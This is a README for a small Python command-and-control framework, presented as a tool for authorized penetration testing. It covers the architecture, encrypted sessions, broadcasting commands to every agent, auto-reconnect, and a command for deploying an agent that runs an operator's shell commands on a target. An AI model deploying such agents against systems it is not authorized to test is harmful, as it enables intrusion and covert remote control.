# ⚠️ C2-Framework-Lite — Minimal Command & Control Framework

> **WARNING:** This software is designed for **authorized security testing and educational purposes ONLY**.  
> Unauthorized access to computer systems is illegal under 18 U.S.C. § 1030 (CFAA) and similar laws worldwide.  
> The author assumes **NO LIABILITY** for misuse. **You have been warned.**

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![Python 3.8+](https://img.shields.io/badge/python-3.8+-blue.svg)](requirements.txt)

---

## Architecture

C2-Framework-Lite uses a **two-component architecture** with AES-encrypted communications:

```mermaid
graph TD
    subgraph "Operator Console"
        CLI["c2> CLI Interface"]
    end

    subgraph "C2 Server"
        SM["Session Manager"]
        CD["Command Dispatcher"]
        CR["Encryption Layer<br/>(AES-256 via Fernet)"]
        LI["Listener Thread<br/>(TCP :4443)"]
    end

    subgraph "Target Environment"
        AG["C2 Agent<br/>(outbound connect)"]
        CE["Command Executor<br/>(subprocess/shell)"]
    end

    CLI -->|"interact/list/broadcast"| SM
    SM -->|"session lookup"| CD
    CD -->|"encrypted cmd"| CR
    CR -->|"AES-256 ciphertext"| LI
    LI -->|"TCP socket"| AG
    AG -->|"decrypt"| CR
    AG -->|"execute"| CE
    CE -->|"output"| AG
    AG -->|"encrypt & return"| LI
    LI -->|"decrypted output"| CD
    CD -->|"display"| CLI

    style AG fill:#4a0000,stroke:#ff0000,color:#fff
    style CE fill:#4a0000,stroke:#ff0000,color:#fff
    style CR fill:#003366,stroke:#0066cc,color:#fff
```

### Data Flow

```mermaid
sequenceDiagram
    participant O as Operator
    participant S as C2 Server
    participant A as C2 Agent

    O->>S: start()
    S->>S: Listener thread (port 4443)
    A->>A: derive_key(password)
    A->>S: TCP connect
    S->>A: encrypt("C2_HANDSHAKE")
    A->>S: encrypt("C2_ACK")
    Note over S,A: Encrypted session established
    O->>S: send_command(session_id, "ls -la")
    S->>A: encrypt("ls -la")
    A->>A: subprocess.run("ls -la")
    A->>S: encrypt(output)
    S->>O: display output
```

---

## Features

| Feature | Description |
|---------|-------------|
| **AES-256 Encryption** | All communications encrypted via PBKDF2-derived Fernet keys |
| **Session Management** | List, interact, and background multiple agent sessions |
| **Encrypted Handshake** | Mutual authentication before command loop begins |
| **Command Broadcasting** | Send one command to all active sessions |
| **Auto-Reconnect** | Agents retry connection with configurable delay |
| **Interactive Console** | Built-in CLI with session interaction mode |

---

## Installation

```bash
# Clone the repository
git clone https://github.com/S8C88/C2-Framework-Lite.git
cd C2-Framework-Lite

# Install dependencies
pip install -r requirements.txt
```

## Usage

### Start the C2 Server

```bash
python3 c2_server.py
```

Follow the prompts to set listen host, port, and encryption password.

### Interactive Console Commands

| Command | Description |
|---------|-------------|
| `list` | List all sessions (active + inactive) |
| `interact <session_id>` | Enter interactive mode with a specific session |
| `broadcast <command>` | Send a command to ALL active sessions |
| `exit` | Shutdown server |

### Deploy the Agent

```bash
python3 c2_agent.py --host <server_ip> --port 4443 --password <password>
```

Options:
- `--host` — C2 server IP address (default: 127.0.0.1)
- `--port` — C2 server port (default: 4443)
- `--password` — Encryption password (must match server)
- `--retries` — Max reconnect attempts, 0 = infinite (default: 0)

---

## Testing

```bash
pip install pytest pytest-mock
python3 -m pytest tests/ -v
```

All network calls are mocked — no real hosts are contacted during tests.

---

## Project Structure

```
C2-Framework-Lite/
├── c2_server.py          # C2 listener with session management
├── c2_agent.py           # Agent with command execution
├── requirements.txt      # Dependencies
├── LICENSE               # MIT License
├── .gitignore
├── README.md             # This file
├── docs/
│   └── engineering-report.md
└── tests/
    └── test_c2.py        # 12+ tests (mocked network)
```

---

## Security Considerations

1. **Change the default password** (`changeme`) before any deployment.
2. The password derives the AES key — use a strong, high-entropy password.
3. Agent connections are **unauthenticated at the TCP level** — use firewall rules.
4. All data in transit is encrypted, but **no forward secrecy** is provided.
5. This is a **minimal framework** — production deployments need hardening (TLS, certificates, etc.).

---

## License

MIT License — Copyright (c) 2026 S8C88. See [LICENSE](LICENSE) for details.

---

*Built for educational purposes and authorized penetration testing only.*
